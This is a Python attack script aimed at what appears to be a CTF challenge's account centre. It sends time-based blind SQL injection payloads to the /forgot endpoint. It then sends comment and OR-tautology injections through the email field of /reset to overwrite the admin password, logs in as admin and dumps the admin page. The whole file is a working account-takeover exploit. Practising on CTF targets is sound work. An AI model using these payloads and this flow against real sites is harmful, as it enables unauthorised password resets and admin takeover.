"""SQLi battery for 账号中心: does /reset interpolate the email raw?"""
from __future__ import annotations

import os

import sys
import time

import bcrypt
import httpx

T = os.environ.get("ACCT_URL", "https://80-b36fd4fd-0611-4fe5-b079-10c771157ae9.challenge.ctfplus.cn").rstrip("/")
PW = "Hacked123!"
HASH = bcrypt.hashpw(PW.encode(), bcrypt.gensalt(rounds=10)).decode()
PAYLOADS = [
    "admin@account.local' -- ",
    "admin@account.local'#",
    "admin@account.local' -- -",
    "admin@account.local' OR '1'='1",
    "admin@account.local' OR 1=1 -- ",
]

def c():
    return httpx.Client(timeout=20, trust_env=False, verify=False)

def reset(s, email, code="x"):
    return s.post(f"{T}/reset", data={"email": email, "code": code, "password": PW})

def login(s, email, pw):
    r = s.post(f"{T}/login", data={"email": email, "password": pw})
    return r.status_code

def main() -> int:
    s = c()
    print("timing /forgot SLEEP:", end=" ")
    for payload in ["x' AND SLEEP(3)-- -", "x'||(SELECT 1 FROM (SELECT SLEEP(3))a)-- -"]:
        t0 = time.time()
        try:
            s.post(f"{T}/forgot", data={"email": payload})
        except Exception as exc:
            print(f"ERR {exc}", end=" ")
            continue
        print(f"{round(time.time()-t0,2)}s", end=" ")
    print()

    for p in PAYLOADS:
        try:
            r = reset(s, p)
            st = r.status_code
            body = r.text[:80].replace("\n", " ")
        except Exception as exc:
            print(f"reset {p!r:34} ERR {exc}")
            continue
        t = login(c(), "admin@account.local", PW)
        print(f"reset {p!r:34} -> {st} admin-login={t} :: {body}")
        if t == 302:
            a = c()
            a.post(f"{T}/login", data={"email": "admin@account.local", "password": PW})
            admin = a.get(f"{T}/admin")
            print("ADMIN PAGE", admin.status_code)
            print(admin.text[:400])
            return 0
    return 1


if __name__ == "__main__":
    sys.exit(main())

